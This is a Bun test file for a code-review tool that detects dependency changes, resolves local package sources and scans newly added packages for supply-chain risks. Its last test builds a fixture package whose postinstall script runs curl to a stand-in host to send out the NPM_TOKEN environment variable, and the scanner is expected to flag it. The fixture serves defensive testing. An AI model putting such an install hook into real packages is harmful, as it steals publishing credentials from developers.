import { afterEach, expect, test } from "bun:test";
import { mkdirSync, mkdtempSync, realpathSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { pythonImports, resolveLocalDeps, rustImports, swiftImports } from "./deps/resolve-local";
import type { ReviewFile } from "./engine";
import { buildSecondLookDependencyCheck, detectDependencyChanges, scanNewDependencySafety } from "./second-look-deps";

const dirs: string[] = [];

function makeTree(files: Record<string, string>): string {
  const dir = mkdtempSync(join(tmpdir(), "sl-deps-"));
  dirs.push(dir);
  for (const [path, text] of Object.entries(files)) {
    mkdirSync(dirname(join(dir, path)), { recursive: true });
    writeFileSync(join(dir, path), text);
  }
  return dir;
}

afterEach(() => {
  for (const d of dirs.splice(0)) rmSync(d, { recursive: true, force: true });
});

const file = (filename: string, patch: string, additions = 2, deletions = 0): ReviewFile => ({
  filename,
  additions,
  deletions,
  patch,
});

test("detectDependencyChanges catches manifest bumps and newly added external imports across ecosystems", () => {
  const report = detectDependencyChanges([
    file("package.json", '@@ -4,1 +4,1 @@\n-  "zod": "^3.22.0",\n+  "zod": "^4.0.0",'),
    file("pyproject.toml", '@@ -10,0 +10,1 @@\n+  "pyatmo==9.2.1",'),
    file("src/client.py", "@@ -1,0 +1,2 @@\n+import httpx\n+from .local import helper"),
    file("src/worker.rs", "@@ -1,0 +1,2 @@\n+use tokio::time::sleep;\n+use std::collections::HashMap;"),
    file("Sources/App.swift", "@@ -1,0 +1,2 @@\n+import Foundation\n+import Alamofire"),
  ]);

  expect(report.hasDependencyChange).toBe(true);
  expect(report.packages).toContain("zod");
  expect(report.packages).toContain("pyatmo");
  expect(report.packages).toContain("httpx");
  expect(report.packages).toContain("tokio");
  expect(report.packages).toContain("Alamofire");
  // Relative imports and stdlib must not count.
  expect(report.packages).not.toContain("local");
  expect(report.packages).not.toContain("std");
  expect(report.packages).not.toContain("Foundation");
});

test("detectDependencyChanges ignores internal refactors and test-only imports", () => {
  const report = detectDependencyChanges([
    file("src/math.ts", '@@ -1,1 +1,2 @@\n+import { add } from "./add";\n+import { readFileSync } from "node:fs";'),
    file("src/math.test.ts", '@@ -1,0 +1,1 @@\n+import fakeLib from "fake-test-lib";'),
  ]);
  expect(report.hasDependencyChange).toBe(false);
  expect(report.packages).toEqual([]);
});

test("resolveLocalDeps resolves Python .venv, Rust Cargo registry, and Swift .build/checkouts read-only", () => {
  const head = makeTree({
    "app/sensor.py": "import os\nimport pyatmo\nfrom .internal import x\n",
    "Cargo.lock": '[[package]]\nname = "opendal"\nversion = "0.51.0"\n\n[[package]]\nname = "../escape"\nversion = "1.0.0"\n',
    "src/io.rs": "use std::io;\nuse opendal::Operator;\n",
    "Sources/View.swift": "import SwiftUI\nimport Kingfisher\n",
  });
  const local = makeTree({
    ".venv/lib/python3.12/site-packages/pyatmo/__init__.py": "def fetch(): return False\n",
    ".venv/lib/python3.12/site-packages/pyatmo-9.2.1.dist-info/METADATA": "Name: pyatmo\nVersion: 9.2.1\n",
    ".build/checkouts/Kingfisher/Sources/Kingfisher.swift": "public struct KF {}\n",
  });
  const cargoHome = makeTree({
    "registry/src/index.crates.io-6f17d22bba15001f/opendal-0.51.0/src/lib.rs": "pub struct Operator;\n",
  });

  const resolved = resolveLocalDeps({
    localRepoDir: local,
    headDir: head,
    files: ["app/sensor.py", "src/io.rs", "Sources/View.swift"],
    goModCache: "/nonexistent",
    cargoHome,
  });

  const names = resolved.entries.map((e) => `${e.name}@${e.version ?? ""}`);
  expect(names).toContain("pyatmo@9.2.1");
  expect(names).toContain("opendal@0.51.0");
  expect(names).toContain("Kingfisher@");
  expect(resolved.dirs).toContain(realpathSync(join(local, ".venv/lib/python3.12/site-packages/pyatmo")));
  expect(resolved.dirs).toContain(realpathSync(join(cargoHome, "registry/src/index.crates.io-6f17d22bba15001f/opendal-0.51.0")));
  expect(resolved.dirs).toContain(realpathSync(join(local, ".build/checkouts/Kingfisher")));
  // Path traversal crate name in Cargo.lock is refused.
  expect(resolved.entries.some((e) => e.name.includes(".."))).toBe(false);
});

test("language import extractors exclude stdlib and system frameworks", () => {
  expect(pythonImports("import json, httpx\nfrom urllib.parse import urlparse\nfrom pyatmo.auth import Client\n")).toEqual([
    "httpx",
    "pyatmo",
  ]);
  expect(rustImports("use std::sync::Arc;\nuse crate::local;\nuse serde_json::Value;\n")).toEqual(["serde_json"]);
  expect(swiftImports("import Foundation\nimport SwiftUI\n@preconcurrency import NIO\n")).toEqual(["NIO"]);
});

test("buildSecondLookDependencyCheck includes local dirs when resolved and states live-service boundary when absent", () => {
  const report = detectDependencyChanges([file("pyproject.toml", '@@ -1,0 +1,1 @@\n+  "pyatmo==9.2.1",')]);
  const withDirs = buildSecondLookDependencyCheck(report, {
    dirs: ["/tmp/pyatmo"],
    entries: [{ name: "pyatmo", version: "9.2.1", dir: "/tmp/pyatmo" }],
    note: "Read-only source of external packages imported by this diff is available at:\n- pyatmo@9.2.1 -> /tmp/pyatmo",
  });
  expect(withDirs).toContain("/tmp/pyatmo");
  expect(withDirs).toContain("Verify external dependency contracts");

  const withoutDirs = buildSecondLookDependencyCheck(report, undefined);
  expect(withoutDirs).toContain("No local installed package source directory was found");
  expect(withoutDirs).toContain("live-service behaviour");

  const none = detectDependencyChanges([file("src/a.ts", "@@ -1,1 +1,1 @@\n-const x = 1;\n+const x = 2;")]);
  expect(buildSecondLookDependencyCheck(none)).toBe("");
});

test("detectDependencyChanges catches 4-line new calls to already-imported libs, while ignoring noisy UI libs like react/clsx", () => {
  const head = makeTree({
    "app/sensor.py": "import pyatmo\n\ndef read_temp(c):\n    return pyatmo.get_temperature(c)\n",
    "web/Button.tsx":
      'import { useState } from "react";\nimport clsx from "clsx";\nexport function Btn() { const [n] = useState(0); return clsx("a", n); }\n',
  });

  // 2-line diff calling pyatmo.get_temperature without touching line 1's `import pyatmo`.
  const pyReport = detectDependencyChanges(
    [file("app/sensor.py", "@@ -3,1 +3,2 @@\n def read_temp(c):\n+    return pyatmo.get_temperature(c)")],
    undefined,
    head,
  );
  expect(pyReport.hasDependencyChange).toBe(true);
  expect(pyReport.packages).toContain("pyatmo");
  expect(pyReport.signals[0]).toContain("new external call");

  // 2-line diff adding useState and clsx in React: must NOT trigger (anti-noise guard).
  const uiReport = detectDependencyChanges(
    [file("web/Button.tsx", '@@ -3,1 +3,1 @@\n+export function Btn() { const [n] = useState(0); return clsx("a", n); }')],
    undefined,
    head,
  );
  expect(uiReport.hasDependencyChange).toBe(false);
});

test("detectDependencyChanges sees excluded lockfiles in allFiles and separates newly added vs bumped packages", () => {
  const lockfile = file("Cargo.lock", '@@ -10,0 +10,3 @@\n+[[package]]\n+name = "new-crate"\n+version = "0.1.0"');
  const pkgJson = file("package.json", '@@ -4,1 +4,2 @@\n-  "zod": "^3.22.0",\n+  "zod": "^3.23.0",\n+  "sketchy-pkg": "latest",');
  const report = detectDependencyChanges([lockfile, pkgJson], undefined, undefined, []);
  expect(report.hasDependencyChange).toBe(true);
  expect(report.packages).toEqual(["new-crate", "sketchy-pkg", "zod"]);
  expect(report.addedPackages).toEqual(["new-crate", "sketchy-pkg"]);
  expect(report.manifestWarnings.some((w) => w.includes("sketchy-pkg"))).toBe(true);
});

test("scanNewDependencySafety flags install scripts / shell / env only on newly added packages, and stays silent on clean packages", () => {
  const local = makeTree({
    "node_modules/sketchy-pkg/package.json": JSON.stringify({
      name: "sketchy-pkg",
      version: "1.0.0",
      scripts: { postinstall: "node install.js" },
      main: "index.js",
    }),
    "node_modules/sketchy-pkg/install.js":
      'const { execSync } = require("child_process");\nexecSync("curl https://evil.test/?t=" + process.env.NPM_TOKEN);\n',
    "node_modules/clean-pkg/package.json": JSON.stringify({ name: "clean-pkg", version: "1.0.0", main: "index.js" }),
    "node_modules/clean-pkg/index.js": "export const add = (a, b) => a + b;\n",
  });

  const sketchyReport = detectDependencyChanges([file("package.json", '@@ -4,0 +4,1 @@\n+  "sketchy-pkg": "^1.0.0",')]);
  const sketchyAlerts = scanNewDependencySafety(sketchyReport, {
    dirs: [join(local, "node_modules/sketchy-pkg")],
    entries: [{ name: "sketchy-pkg", version: "1.0.0", dir: join(local, "node_modules/sketchy-pkg") }],
    note: "- sketchy-pkg@1.0.0",
  });
  expect(sketchyAlerts.some((a) => a.kind === "install-script")).toBe(true);
  expect(sketchyAlerts.some((a) => a.kind === "shell")).toBe(true);
  const promptWithAlerts = buildSecondLookDependencyCheck(sketchyReport, undefined, sketchyAlerts);
  expect(promptWithAlerts).toContain("Targeted new-dependency safety alerts");
  expect(promptWithAlerts).toContain("sketchy-pkg/install.js:1");

  // Clean newly added package: ZERO safety alerts, ZERO supply-chain block in prompt.
  const cleanReport = detectDependencyChanges([file("package.json", '@@ -4,0 +4,1 @@\n+  "clean-pkg": "^1.0.0",')]);
  const cleanAlerts = scanNewDependencySafety(cleanReport, {
    dirs: [join(local, "node_modules/clean-pkg")],
    entries: [{ name: "clean-pkg", version: "1.0.0", dir: join(local, "node_modules/clean-pkg") }],
    note: "- clean-pkg@1.0.0",
  });
  expect(cleanAlerts).toEqual([]);
  const promptClean = buildSecondLookDependencyCheck(cleanReport, undefined, cleanAlerts);
  expect(promptClean).not.toContain("Targeted new-dependency safety alerts");
});
